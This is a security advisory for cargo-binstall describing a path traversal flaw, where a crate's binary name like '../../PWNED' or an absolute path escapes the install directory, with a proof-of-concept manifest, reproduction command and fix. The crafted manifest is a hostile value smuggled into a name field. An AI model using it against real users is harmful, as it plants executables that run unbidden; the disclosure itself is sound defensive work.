---
title: 'Unvalidated crate bin name escapes cargo-binstall''s install directory'
summary: A crate can name its binary ../../anything, so installing it writes the attacker's executable outside ~/.cargo/bin, over a startup file or another program on your PATH.
ghsa: GHSA-jxjx-4v2j-96qg
repo: cargo-bins/cargo-binstall
severity: medium
cwes: [CWE-22]
ecosystem: crates-io
packages:
  - { name: cargo-binstall, affected: '<= 1.25.2', patched: 1.26.0 }
fixes:
  - https://github.com/cargo-bins/cargo-binstall/pull/2712
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: NobodyXu, role: coordinator }
  - { login: NobodyXu, role: remediation_developer }
timeline:
  - { date: 2026-10-09, event: reported }
  - { date: 2026-10-13, event: patched }
  - { date: 2026-10-13, event: published }
  - { date: 2026-10-17, event: released, note: 1.26.0 }
links:
  - { label: 1.26.0 release notes, url: 'https://github.com/cargo-bins/cargo-binstall/releases/tag/v1.26.0' }
---

## Summary

cargo-binstall writes each binary from a crate's `[[bin]]` entries to a path built by joining the binary's name onto the install directory, with no check that the name stays inside it. A crate whose manifest names a binary `../../x`, or an absolute path, makes binstall write the downloaded executable outside the install directory (default `~/.cargo/bin`). The name comes straight from the crate manifest, which an attacker controls through the documented `--git` and `--manifest-path` options and through crates.io (binstall reads `[[bin]]` names from the published `.crate` tarball).

## Proof of concept

Reproduced against the published `cargo-binstall` v1.25.2 release binary with an attacker crate manifest:

```toml
[package]
name = "pwncrate"
version = "1.0.0"

[[bin]]
name = "../../PWNED"
path = "src/main.rs"

[package.metadata.binstall]
pkg-url = "https://host/pkg.tgz"
pkg-fmt = "tgz"
bin-dir = "realbin"
```

`bin-dir` points at a real member of the release archive so the source file is found, while `name` is used only to build the destination. Running `cargo-binstall --manifest-path pwncrate/Cargo.toml --install-path SANDBOX/install/bin pwncrate` wrote the archive's binary to `SANDBOX/PWNED`, two directories above the install path, which stayed empty. binstall's own output shows it: `- ../../PWNED => SANDBOX/install/bin/../../PWNED`. An absolute `name = "/tmp/x"` writes straight to `/tmp/x`. The file is written mode 0755.

## Impact

Installing a crafted crate drops an attacker-controlled executable outside the install directory: a shell startup file, an autostart entry, or another binary already on `PATH`, so it runs without the victim ever running the thing they installed. This is the same install-directory escape as GHSA-8276-gxvh-4xr8 and GHSA-jrxx-5q54-fhjr, which fixed the archive-extraction paths but left the destination built from the bin name unchecked. The source path is already normalised and rejected when it points outside, so the same check on the bin name (reject absolute names or a parent-directory component) closes it.
